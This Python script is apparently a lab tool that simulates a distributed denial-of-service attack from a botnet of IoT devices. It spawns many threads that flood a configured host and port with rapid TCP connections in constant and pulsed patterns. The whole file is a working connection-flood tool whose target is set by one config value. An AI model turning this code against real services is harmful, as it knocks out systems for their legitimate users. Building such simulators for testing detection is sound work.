"""
DoS Attack Simulator - Mimics botnet of compromised IoT devices
"""

import socket
import threading
import time
import random
import json
from datetime import datetime
from colorama import init, Fore, Style
import config

init(autoreset=True)

class DoSAttackSimulator:
    """Simulates distributed DoS attack from multiple compromised devices"""
    
    def __init__(self, num_bots):
        self.num_bots = num_bots
        self.host = config.HOST
        self.port = config.PORT
        self.running = False
        self.attack_threads = []
        self.stats = {
            'packets_sent': 0,
            'start_time': None,
            'end_time': None,
            'errors': 0
        }
        self.lock = threading.Lock()
        
    def attack_worker(self, bot_id):
        """Single bot sending attack traffic"""
        while self.running:
            try:
                # Create socket for each attack packet
                client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                client.settimeout(0.5)  # Short timeout
                
                try:
                    client.connect((self.host, self.port))
                    
                    # Create malicious packet
                    attack_packet = {
                        'type': 'attack_traffic',
                        'bot_id': bot_id,
                        'timestamp': time.time(),
                        'payload': 'X' * random.randint(10, 100)  # Variable size payload
                    }
                    
                    client.send(json.dumps(attack_packet).encode())
                    client.close()
                    
                    # Update statistics
                    with self.lock:
                        self.stats['packets_sent'] += 1
                        
                except socket.timeout:
                    with self.lock:
                        self.stats['errors'] += 1
                except ConnectionRefusedError:
                    # Server might be down
                    with self.lock:
                        self.stats['errors'] += 1
                    time.sleep(0.1)
                except Exception as e:
                    with self.lock:
                        self.stats['errors'] += 1
                        
                # Attack interval - very fast for DoS
                if config.ATTACK_BURST_MODE:
                    # Burst mode: send multiple packets quickly, then pause
                    interval = random.uniform(0.001, 0.01)
                else:
                    interval = random.uniform(
                        config.ATTACK_INTERVAL[0],
                        config.ATTACK_INTERVAL[1]
                    )
                time.sleep(interval)
                
            except Exception as e:
                with self.lock:
                    self.stats['errors'] += 1
                time.sleep(0.01)
    
    def start_attack(self, duration=None):
        """Start the DoS attack"""
        if self.running:
            print(f"{Fore.YELLOW}Attack already running{Style.RESET_ALL}")
            return
        
        self.running = True
        self.stats['start_time'] = time.time()
        
        print(f"""
{Fore.RED}{'='*60}
🔥 DoS ATTACK SIMULATION STARTED 🔥
{'='*60}
Number of Bots: {self.num_bots}
Attack Pattern: {'Burst Mode' if config.ATTACK_BURST_MODE else 'Constant'}
Target: {self.host}:{self.port}
{'='*60}{Style.RESET_ALL}
        """)
        
        # Launch attack threads
        for bot_id in range(self.num_bots):
            thread = threading.Thread(
                target=self.attack_worker,
                args=(f"BOT_{bot_id:03d}",)
            )
            thread.daemon = True
            thread.start()
            self.attack_threads.append(thread)
        
        # Monitor attack if duration specified
        if duration:
            print(f"{Fore.YELLOW}Attack will run for {duration} seconds...{Style.RESET_ALL}")
            time.sleep(duration)
            self.stop_attack()
        else:
            print(f"{Fore.RED}Attack running indefinitely. Press Ctrl+C to stop.{Style.RESET_ALL}")
    
    def stop_attack(self):
        """Stop the DoS attack"""
        if not self.running:
            return
        
        self.running = False
        self.stats['end_time'] = time.time()
        
        # Wait for threads to finish
        for thread in self.attack_threads:
            thread.join(timeout=1)
        
        duration = self.stats['end_time'] - self.stats['start_time']
        packets_per_second = self.stats['packets_sent'] / duration if duration > 0 else 0
        
        print(f"""
{Fore.YELLOW}{'='*60}
ATTACK SIMULATION STOPPED
{'='*60}
Duration: {duration:.2f} seconds
Packets Sent: {self.stats['packets_sent']:,}
Average Rate: {packets_per_second:.0f} packets/second
Errors: {self.stats['errors']}
Total Traffic: ~{self.stats['packets_sent'] * 55 / 1024:.2f} KB
{'='*60}{Style.RESET_ALL}
        """)
    
    def get_attack_stats(self):
        """Get current attack statistics"""
        if self.running:
            duration = time.time() - self.stats['start_time']
            rate = self.stats['packets_sent'] / duration if duration > 0 else 0
            return {
                'running': True,
                'duration': duration,
                'packets_sent': self.stats['packets_sent'],
                'rate': rate,
                'errors': self.stats['errors']
            }
        else:
            return {'running': False}

class AttackPatterns:
    """Different attack patterns for testing"""
    
    @staticmethod
    def constant_rate_attack(num_bots, rate_per_bot, duration):
        """Constant rate attack"""
        print(f"{Fore.RED}Starting CONSTANT RATE attack{Style.RESET_ALL}")
        attacker = DoSAttackSimulator(num_bots)
        attacker.start_attack(duration)
        return attacker
    
    @staticmethod
    def variable_rate_attack(num_bots, duration):
        """Attack with varying intensity"""
        print(f"{Fore.RED}Starting VARIABLE RATE attack (pulsing){Style.RESET_ALL}")
        attacker = DoSAttackSimulator(num_bots)
        
        # Custom attack pattern
        def pulsed_attack():
            attacker.running = True
            attacker.stats['start_time'] = time.time()
            
            end_time = time.time() + duration
            while time.time() < end_time:
                # Pulse: 5 seconds high intensity, 2 seconds low
                for _ in range(5):
                    # High intensity
                    for bot in range(num_bots):
                        try:
                            client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                            client.connect((config.HOST, config.PORT))
                            client.send(b"ATTACK_PULSE_HIGH")
                            client.close()
                            with attacker.lock:
                                attacker.stats['packets_sent'] += 1
                        except:
                            with attacker.lock:
                                attacker.stats['errors'] += 1
                    time.sleep(0.001)  # Very short delay
                
                # Low intensity period
                time.sleep(2)
            
            attacker.running = False
        
        attack_thread = threading.Thread(target=pulsed_attack)
        attack_thread.start()
        return attacker

if __name__ == "__main__":
    try:
        # Start standard attack
        attacker = DoSAttackSimulator(config.ATTACK_THREADS)
        
        if config.ATTACK_DURATION > 0:
            attacker.start_attack(config.ATTACK_DURATION)
        else:
            attacker.start_attack()
            
        # Display live statistics
        while attacker.running:
            time.sleep(5)
            stats = attacker.get_attack_stats()
            if stats['running']:
                print(f"{Fore.RED}Attack Stats - Duration: {stats['duration']:.0f}s, "
                      f"Rate: {stats['rate']:.0f} pps, "
                      f"Total: {stats['packets_sent']:,} packets{Style.RESET_ALL}")
                
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}Stopping attack...{Style.RESET_ALL}")
        attacker.stop_attack()